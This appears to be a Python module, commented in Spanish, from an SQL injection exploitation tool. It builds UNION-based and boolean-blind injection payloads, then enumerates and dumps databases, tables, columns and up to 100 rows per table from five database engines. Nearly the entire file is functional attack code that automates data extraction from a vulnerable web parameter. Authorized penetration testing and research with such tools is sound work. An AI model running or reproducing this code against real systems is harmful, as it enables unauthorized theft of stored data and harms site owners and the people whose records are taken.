"""Volcado de bases de datos, tablas, columnas y filas con la inyección.

Dos vías:
  * union-based: usa una columna visible del UNION SELECT y envuelve la
    expresión en marcadores 'VAX[' ... ']VAX' para extraerla de la respuesta.
  * boolean-blind: si no hay UNION reflejado, extrae carácter a carácter con
    comparaciones ASCII(SUBSTR(...)) > mid (búsqueda binaria).
"""

import html
import re

from . import engines
from . import http as http_mod
from .scanner import COMMENT

SUPPORTED_ENGINES = ("mysql", "sqlite", "postgres", "mssql", "oracle")


def quote_ident(engine, name):
    if engine == "mysql":
        return "`%s`" % name.replace("`", "``")
    return '"%s"' % name.replace('"', '""')


def _split_top_level(body):
    """Parte por comas de nivel 0 (respeta paréntesis)."""
    parts, depth, start = [], 0, 0
    for i, ch in enumerate(body):
        if ch == "(":
            depth += 1
        elif ch == ")":
            depth -= 1
        elif ch == "," and depth == 0:
            parts.append(body[start:i])
            start = i + 1
    parts.append(body[start:])
    return parts


class Dumper(object):
    def __init__(self, scanner, result, verbose=False):
        self.scanner = scanner
        self.result = result
        self.target = result.target
        names = [n for n, _ in self.target.params]
        self.idx = names.index(result.parameter)
        self.original = self.target.params[self.idx][1]
        self.context = result.context or "string"
        self.union = result.union
        self.boolean = result.boolean
        self.engine = result.engine
        self.verbose = verbose
        self.method = "union" if self.union else ("blind" if self.boolean else None)
        self.blind_requests = 0
        if self.boolean:
            self._r_true = self.boolean["r_true"]
            self._r_false = self.boolean["r_false"]

    # ================================================================== #
    # primitivas
    # ================================================================== #
    def _union_extract(self, engine, expr):
        dialect = engines.SQLDialect(engine)
        cols = ["NULL"] * self.union["columns"]
        cols[self.union["visible"]] = dialect.marked(expr)
        prefix = self.original + ("' UNION SELECT " if self.context == "string"
                                  else " UNION SELECT ")
        payload = prefix + ", ".join(cols) + " " + COMMENT
        resp = self.scanner.send(self.target, self.target.with_value(self.idx, payload))
        match = re.search(r"VAX\[(.*?)\]VAX", resp.text, re.DOTALL)
        if not match:
            return None
        return html.unescape(match.group(1))

    def _blind_payload(self, condition):
        prefix = self.original + ("' AND (" if self.context == "string" else " AND (")
        return prefix + condition + ") " + COMMENT

    def _blind_true(self, condition):
        if not self.boolean:
            return False
        resp = self.scanner.send(self.target,
                                 self.target.with_value(self.idx, self._blind_payload(condition)))
        self.blind_requests += 1
        return (http_mod.similar(resp, self._r_true)
                and not http_mod.similar(resp, self._r_false))

    def _blind_length(self, dialect, expr):
        hi = 1
        while hi <= 100000 and self._blind_true("%s > %d" % (dialect.length(expr), hi)):
            hi *= 2
        lo = 0
        while lo < hi:
            mid = (lo + hi) // 2
            if self._blind_true("%s > %d" % (dialect.length(expr), mid)):
                lo = mid + 1
            else:
                hi = mid
        return lo

    def _blind_extract(self, engine, expr):
        dialect = engines.SQLDialect(engine)
        length = self._blind_length(dialect, expr)
        if length <= 0 or length > 4096:
            return ""
        chars = []
        for pos in range(1, length + 1):
            lo, hi = 0, 127
            while lo < hi:
                mid = (lo + hi) // 2
                if self._blind_true("%s > %d" % (dialect.ascii(expr, pos), mid)):
                    lo = mid + 1
                else:
                    hi = mid
            chars.append(chr(lo))
        return "".join(chars)

    def extract(self, engine, expr):
        """Extrae el valor de la expresión SQL `expr` (sin paréntesis exteriores)."""
        if self.union:
            return self._union_extract(engine, expr)
        if self.boolean:
            return self._blind_extract(engine, expr)
        return None

    # ================================================================== #
    # elegir motor si la detección no lo dio
    # ================================================================== #
    def _resolve_engine(self):
        candidates = [self.engine] if self.engine else list(SUPPORTED_ENGINES)
        if self.engine:
            return candidates
        for eng in candidates:
            dialect = engines.SQLDialect(eng)
            text = self.extract(eng, dialect.databases_expr())
            if text is not None and text.strip():
                return [eng]
        return []

    # ================================================================== #
    # volcado
    # ================================================================== #
    def dump(self):
        out = {
            "technique": self.method,
            "database_engine": self.engine,
            "databases": [],
            "tables": [],
            "columns": {},
            "data": {},
        }
        if self.method is None:
            out["error"] = "sin UNION reflejado ni oráculo booleano: no se puede volcar"
            return out
        candidates = self._resolve_engine()
        if not candidates:
            out["error"] = "no se pudo identificar el motor para el volcado"
            return out
        engine = candidates[0]
        out["database_engine"] = engine
        dialect = engines.SQLDialect(engine)

        databases_text = self.extract(engine, dialect.databases_expr())
        out["databases"] = self._split(databases_text)

        tables_text = self.extract(engine, dialect.tables_expr())
        out["tables"] = self._split(tables_text)

        columns = self._columns(engine, dialect)
        out["columns"] = columns

        for table in out["tables"]:
            cols = columns.get(table) or []
            if not cols:
                continue
            out["data"][table] = self._dump_table(engine, table, cols)
        return out

    @staticmethod
    def _split(text):
        if not text:
            return []
        return [part for part in text.split("@@") if part != ""]

    def _columns(self, engine, dialect):
        text = self.extract(engine, dialect.columns_expr())
        if not text:
            return {}
        if engine == "sqlite":
            return self._parse_sqlite_schema(text)
        columns = {}
        for pair in text.split("@@"):
            if ":" not in pair:
                continue
            table, column = pair.split(":", 1)
            columns.setdefault(table, []).append(column)
        return columns

    @staticmethod
    def _parse_sqlite_schema(text):
        columns = {}
        for statement in text.split("@@"):
            match = re.match(
                r'\s*CREATE\s+TABLE\s+(?:IF\s+NOT\s+EXISTS\s+)?["`\[]?(\w+)["`\]]?\s*\(',
                statement, re.IGNORECASE)
            if not match:
                continue
            table = match.group(1)
            body = statement[match.end():]
            close = body.rfind(")")
            if close >= 0:
                body = body[:close]
            cols = []
            for part in _split_top_level(body):
                part = part.strip()
                if not part:
                    continue
                head = part.split()[0].upper()
                if head in ("PRIMARY", "UNIQUE", "FOREIGN", "CHECK", "CONSTRAINT", "KEY"):
                    continue
                name = part.split()[0].strip('"`[]')
                cols.append(name)
            if cols:
                columns[table] = cols
        return columns

    def _dump_table(self, engine, table, columns):
        dialect = engines.SQLDialect(engine)
        quoted = [quote_ident(engine, c) for c in columns]
        row_expr = dialect.row(quoted)
        qtable = quote_ident(engine, table)
        if engine == "mssql":
            inner = "SELECT TOP 100 %s AS r FROM %s" % (row_expr, qtable)
        elif engine == "oracle":
            inner = "SELECT %s AS r FROM %s FETCH FIRST 100 ROWS ONLY" % (row_expr, qtable)
        else:
            inner = "SELECT %s AS r FROM %s LIMIT 100" % (row_expr, qtable)
        if engine == "oracle":
            query = "SELECT %s FROM (%s) sub" % (dialect.group_concat("r"), inner)
        else:
            query = "SELECT %s FROM (%s) AS sub" % (dialect.group_concat("r"), inner)
        text = self.extract(engine, query)
        if not text:
            return []
        rows = []
        for line in text.split("@@"):
            rows.append(line.split("|"))
        return rows
